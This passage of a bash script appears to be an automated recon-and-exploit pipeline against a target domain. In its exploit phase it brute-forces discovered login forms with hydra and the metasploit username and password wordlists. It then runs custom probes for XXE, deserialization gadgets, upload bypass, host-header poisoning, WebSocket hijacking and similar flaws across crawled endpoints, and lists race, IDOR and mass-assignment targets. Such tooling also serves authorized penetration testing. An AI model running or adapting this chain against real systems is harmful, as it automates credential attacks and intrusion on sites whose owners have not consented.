      HOST=$(echo "$lp" | grep -oP 'https?://\K[^:/]+')
      PORT=$(echo "$lp" | grep -oP ':\K[0-9]+' | head -1)
      [ -z "$PORT" ] && PORT=80
      [ "$(echo "$lp" | grep -c 'https')" = "1" ] && [ "$PORT" = "80" ] && PORT=443
      log "P9k form: action=$ACTION user=$USERFIELD pass=$PASSFIELD host=$HOST:$PORT"
      timeout 60 hydra -L /usr/share/wordlists/metasploit/unix_users.txt \
        -P /usr/share/wordlists/metasploit/unix_passwords.txt \
        -s "$PORT" "$HOST" http-form-post \
        "action=${ACTION}&${USERFIELD}=^USER&${PASSFIELD}=^PASS:F=~invalid|incorrect|wrong|error|failed|denied|log ?in" \
        2>>"$LOG" | head -20 >>"$OUT/exploit/hydra.txt" 2>>"$LOG" || true
    done < "$OUT/exploit/login_pages.txt"
    log "P9k hydra done (http-form-post + form extraction)"
  else log "P9k no login pages found"; fi
else log "skip hydra"; fi

# --- 9l: Generate manual exploit targets file (for race/IDOR/mass-assign) ---
{
  echo "# === MANUAL EXPLOIT TARGETS (auto-generated from recon) ==="
  echo "# These need manual specification — review and fill in:"
  echo ""
  echo "# Race condition targets (endpoints that modify state):"
  grep -iE '/api/.*(redeem|vote|like|transfer|withdraw|checkout|pay|order|submit|apply|claim|use)' "$OUT/crawl/katana.txt" 2>/dev/null | head -10
  echo "  → Run: python3 tools/exploit/race-condition.py <URL> 20 <METHOD> <DATA>"
  echo ""
  echo "# IDOR/BOLA targets (API paths with IDs):"
  grep -iE '/api/.*(user|account|order|invoice|profile|document|file|message|payment)' "$OUT/crawl/katana.txt" 2>/dev/null | head -10
  echo "  → Run: python3 tools/exploit/idor-bola.py <URL_with_ID_MARKER> ID_MARKER <start_id>"
  echo ""
  echo "# Mass assignment targets (PUT/PATCH/POST to user/profile/account):"
  grep -iE '/api/.*(register|profile|user|account|update|settings)' "$OUT/crawl/katana.txt" 2>/dev/null | head -10
  echo "  → Run: python3 tools/exploit/mass-assign.py <URL> <METHOD> <base_data>"
} > "$OUT/exploit/manual_targets.txt"
log "P9l manual exploit targets generated → exploit/manual_targets.txt"

# --- 9m: open-redirect.py (unvalidated redirect) ---
if [ -f tools/exploit/open-redirect.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9m open-redirect (custom — redirect bypass)"
  grep -iE '(redir|redirect|next|url|return|go|back|forward|rurl|continue|dest|link|to|target|loc|view|page|site|ref|callback|return_url|redirect_url|image_url)' "$PARAM_URLS" 2>/dev/null | head -5 > "$OUT/exploit/redirect_targets.txt"
  while read -r url; do
    param=$(echo "$url" | grep -oP '\?\K[^=]+' | head -1)
    [ -n "$param" ] && timeout 15 python3 tools/exploit/open-redirect.py "$url" "$param" 2>>"$LOG"
  done < "$OUT/exploit/redirect_targets.txt" >>"$OUT/exploit/open-redirect.txt" 2>>"$LOG"
  log "P9m open-redirect done"
else log "skip open-redirect"; fi

# --- 9n: xxe-probe.py (XML external entity) ---
if [ -f tools/exploit/xxe-probe.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9n xxe-probe (custom — entity injection)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  # Test common XML endpoints
  for ep in /api /api/xml /api/soap /xmlrpc /feed /rss /api/v1/upload; do
    timeout 15 python3 tools/exploit/xxe-probe.py "${alive_url}${ep}" 2>>"$LOG"
  done >>"$OUT/exploit/xxe-probe.txt" 2>>"$LOG"
  log "P9n xxe-probe done"
else log "skip xxe-probe"; fi

# --- 9o: host-header.py (password reset poisoning + cache poisoning) ---
if [ -f tools/exploit/host-header.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9o host-header injection (custom — header poisoning)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  timeout 15 python3 tools/exploit/host-header.py "$alive_url" 2>>"$LOG" >>"$OUT/exploit/host-header.txt"
  log "P9o host-header done"
else log "skip host-header"; fi

# --- 9p: hpp.py (HTTP parameter pollution) ---
if [ -f tools/exploit/hpp.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9p hpp (custom — parameter pollution)"
  head -3 "$PARAM_URLS" 2>/dev/null | while read -r url; do
    param=$(echo "$url" | grep -oP '\?\K[^=]+' | head -1)
    val=$(echo "$url" | grep -oP "${param}=\K[^&]*" | head -1)
    [ -n "$param" ] && timeout 10 python3 tools/exploit/hpp.py "$url" "$param" "${val:-test}" 2>>"$LOG"
  done >>"$OUT/exploit/hpp.txt" 2>>"$LOG"
  log "P9p hpp done"
else log "skip hpp"; fi

# --- 9q: prototype-pollution.py (JS prototype pollution) ---
if [ -f tools/exploit/prototype-pollution.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9q prototype-pollution (custom — JS proto pollution)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  timeout 15 python3 tools/exploit/prototype-pollution.py "$alive_url" 2>>"$LOG" >>"$OUT/exploit/prototype-pollution.txt"
  log "P9q prototype-pollution done"
else log "skip prototype-pollution"; fi

# --- 9r: websocket-hijack.py (CSWSH — cross-site WebSocket hijack) ---
if [ -f tools/exploit/websocket-hijack.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9r websocket-hijack (custom — CSWSH)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  timeout 30 python3 tools/exploit/websocket-hijack.py "$alive_url" 2>>"$LOG" >>"$OUT/exploit/websocket-hijack.txt"
  log "P9r websocket-hijack done"
else log "skip websocket-hijack"; fi

# --- 9s: csp-check.py (Content-Security-Policy bypass analysis) ---
if [ -f tools/exploit/csp-check.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9s csp-check (custom — CSP bypass analysis)"
  while read -r alive; do
    timeout 10 python3 tools/exploit/csp-check.py "$alive" 2>>"$LOG"
  done < "$OUT/http/alive.txt" >>"$OUT/exploit/csp-check.txt" 2>>"$LOG"
  log "P9s csp-check done"
else log "skip csp-check"; fi

# --- 9t: clickjack-check.py (UI redressing / iframe) ---
if [ -f tools/exploit/clickjack-check.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9t clickjack-check (custom — iframe clickjacking)"
  while read -r alive; do
    timeout 10 python3 tools/exploit/clickjack-check.py "$alive" 2>>"$LOG"
  done < "$OUT/http/alive.txt" >>"$OUT/exploit/clickjack-check.txt" 2>>"$LOG"
  log "P9t clickjack-check done"
else log "skip clickjack-check"; fi

# --- 9u: cors-check.py + rate-limit-test.py (existing tools from tools/web/) ---
if [ -f tools/web/cors-check.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9u cors-check (existing — CORS misconfig)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  timeout 15 python3 tools/web/cors-check.py "$alive_url" 2>>"$LOG" >>"$OUT/exploit/cors-check.txt"
  log "P9u cors-check done"
else log "skip cors-check"; fi
if [ -f tools/web/rate-limit-test.py ] && [ -s "$OUT/http/alive.txt" ]; then
  log "P9u rate-limit-test (existing — rate limit probe)"
  alive_url=$(head -1 "$OUT/http/alive.txt" 2>/dev/null)
  timeout 30 python3 tools/web/rate-limit-test.py "$alive_url" 2>>"$LOG" >>"$OUT/exploit/rate-limit.txt"
  log "P9u rate-limit-test done"
else log "skip rate-limit-test"; fi

# --- 9v: deser-probe.py (deserialization — Java/PHP/Python/.NET/YAML gadgets) ---
if [ -f tools/exploit/deser-probe.py ] && [ -s "$PARAM_URLS" ]; then
  log "P9v deser-probe (custom — serialized gadget payloads)"
  while read -r url; do
    timeout 15 python3 tools/exploit/deser-probe.py "$url" 2>>"$LOG"
  done < "$PARAM_URLS" | head -100 >>"$OUT/exploit/deser-probe.txt" 2>>"$LOG"
  log "P9v deser hits: $(grep -c '^HIT' "$OUT/exploit/deser-probe.txt" 2>/dev/null || echo 0)"
else log "skip deser-probe (no param URLs)"; fi

# --- 9w: upload-bypass.py (file upload validation bypass) ---
UPLOAD_TARGETS="$OUT/exploit/upload_targets.txt"
cat "$OUT/crawl/katana.txt" "$OUT/crawl/hakrawler.txt" 2>/dev/null \
  | grep -iE '/upload|/file|/attach|/media|/avatar|/image' \
  | grep -oE 'https?://[^ ]+' | sort -u | head -5 > "$UPLOAD_TARGETS"
if [ -f tools/exploit/upload-bypass.py ] && [ -s "$UPLOAD_TARGETS" ]; then
  log "P9w upload-bypass (custom — extension/content-type tricks, $(wc -l <"$UPLOAD_TARGETS") targets)"
  while read -r u; do
    timeout 20 python3 tools/exploit/upload-bypass.py "$u" 2>>"$LOG"
  done < "$UPLOAD_TARGETS" >>"$OUT/exploit/upload-bypass.txt" 2>>"$LOG"
  log "P9w upload hits: $(grep -c '^HIT' "$OUT/exploit/upload-bypass.txt" 2>/dev/null || echo 0)"
else log "P9w no upload endpoints found (skip)"; fi

log "P9 exploit phase complete (19 vector blocks: 9a-9w)"

# =========================================================================
# SUMMARY
# =========================================================================
stage "SUMMARY"
{
  echo "target:    $DOMAIN"
  echo "run:       $STAMP"
  echo ""
  echo "── Passive Discovery ──"
  echo "subs:      $(wc -l <"$OUT/subs/unique.txt" 2>/dev/null || echo 0)"
  echo "sources:   $(ls "$OUT/subs/"*.txt 2>/dev/null | wc -l) passive sources run"
  echo "wayback:   $(wc -l <"$OUT/wayback/gau.txt" 2>/dev/null || echo 0)"
  echo "api surface: $(wc -l <"$OUT/api/surface.txt" 2>/dev/null || echo 0) endpoints"
  echo "paramspider: $(wc -l <"$OUT/api/paramspider.txt" 2>/dev/null || echo 0) param URLs"
  echo "vhosts:    $(grep -c '"status"' "$OUT/crawl/vhosts.json" 2>/dev/null || echo 0) found"
  echo "favicon:   $(wc -l <"$OUT/http/favicon_hash.txt" 2>/dev/null || echo 0) hashed"
  echo "perm subs: $(wc -l <"$OUT/subs/permutations.txt" 2>/dev/null || echo 0)"
  echo "reverseIP: $(grep -cv '^$' "$OUT/meta/reverse_ip.txt" 2>/dev/null || echo 0)"
  echo ""
  echo "── Active Discovery ──"
  echo "resolved:  $(wc -l <"$OUT/http/resolved.txt" 2>/dev/null || echo 0)"
  echo "alive:     $(wc -l <"$OUT/http/alive.txt" 2>/dev/null || echo 0)"
  echo "ports:     $(wc -l <"$OUT/ports/naabu.txt" 2>/dev/null || echo 0)"
  echo "crawl:     $(wc -l <"$OUT/crawl/katana.txt" 2>/dev/null || echo 0)"
  echo "hakrawler: $(wc -l <"$OUT/crawl/hakrawler.txt" 2>/dev/null || echo 0)"
  echo "js mine:   $(ls "$OUT/crawl/linkfinder_"*.txt 2>/dev/null | wc -l || echo 0) files"
  echo ""
  echo "── SSL/TLS ──"
  echo "testssl:   $(ls "$OUT/http/testssl_"*.txt 2>/dev/null | wc -l || echo 0)"
  echo "sslyze:    $(ls "$OUT/http/sslyze_"*.json 2>/dev/null | wc -l || echo 0)"
  echo "sslscan:   $(ls "$OUT/http/sslscan_"*.txt 2>/dev/null | wc -l || echo 0)"
  echo ""
  echo "── Cloud ──"
  echo "cloud_enum: $(grep -c 'FOUND' "$OUT/meta/cloud_enum.txt" 2>/dev/null || echo 0) hits"
  echo "s3scanner:  $(wc -l <"$OUT/meta/s3scanner.txt" 2>/dev/null || echo 0)"
  echo ""
  echo "── OSINT ──"
  echo "sherlock:  $(grep -c 'FOUND' "$OUT/osint/sherlock.txt" 2>/dev/null || echo 0)"
  echo "socialscan: $(wc -l <"$OUT/osint/socialscan.txt" 2>/dev/null || echo 0)"
  echo ""
  echo "── Tool Outputs ──"
  echo "whatweb:   $([ -f "$OUT/http/whatweb.txt" ] && echo yes || echo no)"
  echo "wafw00f:   $([ -f "$OUT/http/waf_*.json" ] && echo yes || echo no)"
  echo "arjun:     $([ -f "$OUT/params/arjun.json" ] && echo yes || echo no)"
  echo "ffuf:      $(ls "$OUT/brute/"*.json 2>/dev/null | wc -l || echo 0) results"
  echo "ferox:     $(ls "$OUT/brute/"*.txt 2>/dev/null | wc -l || echo 0) results"
  echo "nuclei:    $(wc -l <"$OUT/nuclei/hits.txt" 2>/dev/null || echo 0)"
  echo "dalfox:    $(wc -l <"$OUT/xss/dalfox.txt" 2>/dev/null || echo 0)"
  echo "nmap:      $([ -f "$OUT/ports/nmap.txt" ] && echo yes || echo no)"
  echo "nmap UDP:  $([ -f "$OUT/ports/nmap_udp.txt" ] && echo yes || echo no)"
  echo "scrapling: $([ -f "$OUT/meta/scrapling.json" ] && echo yes || echo no)"
  echo "secrets:   $(wc -l <"$OUT/secrets/hits.txt" 2>/dev/null || echo 0) regex + $(jq 'length' "$OUT/secrets/gitleaks.json" 2>/dev/null || echo 0) gitleaks"
  echo "robots:    $(wc -l <"$OUT/crawl/robots_disallow.txt" 2>/dev/null || echo 0) disallow paths"
  echo ""
  echo "── Intel Correlation (blitzstrike) ──"
  echo "port-intel: $(grep -c '^== PORT' "$OUT/ports/port_intel.txt" 2>/dev/null || echo 0) ports correlated"
  echo "tech-intel: $(grep -c '^== TECH' "$OUT/http/tech_intel.txt" 2>/dev/null || echo 0) techs matched, $(wc -l <"$OUT/http/tech_paths.txt" 2>/dev/null || echo 0) path hits"
  echo "waf-detect: $(grep -c 'WAF:' "$OUT/http/waf_detect.txt" 2>/dev/null || echo 0) WAF detected"
  echo "cve-intel:  $(grep -oE '[0-9]+ distinct' "$OUT/meta/cve_intel.txt" 2>/dev/null | head -1 || echo 0) CVEs correlated"
  echo "fuzzlist:  $(wc -l <"$OUT/params/fuzz_points.txt" 2>/dev/null || echo 0) param names"
  echo ""
  echo "── Exploit (P9 auto-chain) ──"
  echo "jwt tokens: $(wc -l <"$OUT/exploit/jwt_tokens.txt" 2>/dev/null || echo 0) (decode+tamper+crack)"
  echo "nosqli:    $(grep -c '^HIT' "$OUT/exploit/nosqli-probe.txt" 2>/dev/null || echo 0) hits"
  echo "deser:     $(grep -c '^HIT' "$OUT/exploit/deser-probe.txt" 2>/dev/null || echo 0) hits"
  echo "upload:    $(grep -c '^HIT' "$OUT/exploit/upload-bypass.txt" 2>/dev/null || echo 0) hits"
  echo "param URLs: $(wc -l <"$OUT/exploit/param_urls.txt" 2>/dev/null || echo 0)"
  echo "sqlmap:    $(grep -c 'is vulnerable' "$OUT/exploit/sqlmap.txt" 2>/dev/null || echo 0) vulns"
  echo "sqli-probe: $(grep -c 'HIT\|POTENTIAL' "$OUT/exploit/sqli-probe.txt" 2>/dev/null || echo 0) hits"
  echo "lfi-scan:  $(grep -c 'HIT' "$OUT/exploit/lfi-scanner.txt" 2>/dev/null || echo 0) hits"
  echo "ssti:      $(grep -c 'HIT\|POTENTIAL' "$OUT/exploit/ssti-detect.txt" 2>/dev/null || echo 0) hits"
  echo "ssrf:      $(grep -c 'HIT\|META_LEAK\|FILE_LEAK' "$OUT/exploit/ssrf-probe.txt" 2>/dev/null || echo 0) hits"
  echo "auth-bound: $(wc -l <"$OUT/exploit/auth-boundary.txt" 2>/dev/null || echo 0) classified"
  echo "jwt:       $(wc -l <"$OUT/exploit/jwt_tokens.txt" 2>/dev/null || echo 0) tokens"
  echo "hydra:     $(grep -c 'host:' "$OUT/exploit/hydra.txt" 2>/dev/null || echo 0) attempts"
  echo "open-redir: $(grep -c 'HIT\|REDIRECT' "$OUT/exploit/open-redirect.txt" 2>/dev/null || echo 0) hits"
  echo "xxe:       $(grep -c 'HIT' "$OUT/exploit/xxe-probe.txt" 2>/dev/null || echo 0) hits"
  echo "host-header: $(grep -c 'HIT' "$OUT/exploit/host-header.txt" 2>/dev/null || echo 0) hits"
  echo "hpp:       $(grep -cv '^$' "$OUT/exploit/hpp.txt" 2>/dev/null || echo 0) tested"
  echo "proto-poll: $(grep -c 'HIT' "$OUT/exploit/prototype-pollution.txt" 2>/dev/null || echo 0) hits"
  echo "websocket: $(grep -c 'CONNECTED\|CSWSH' "$OUT/exploit/websocket-hijack.txt" 2>/dev/null || echo 0) hits"
  echo "csp:       $(grep -c 'bypass\|MISSING\|CRITICAL' "$OUT/exploit/csp-check.txt" 2>/dev/null || echo 0) issues"
  echo "clickjack: $(grep -c 'VULNERABLE' "$OUT/exploit/clickjack-check.txt" 2>/dev/null || echo 0) vulns"
  echo "cors:      $(grep -c 'HIT\|reflect\|allow' "$OUT/exploit/cors-check.txt" 2>/dev/null || echo 0) issues"
  echo "rate-limit: $(grep -c 'no.*limit\|throttl\|429' "$OUT/exploit/rate-limit.txt" 2>/dev/null || echo 0) findings"
  echo "manual targets: $(wc -l <"$OUT/exploit/manual_targets.txt" 2>/dev/null || echo 0) lines"
} | tee "$OUT/meta/summary.txt"
log "done -> $OUT"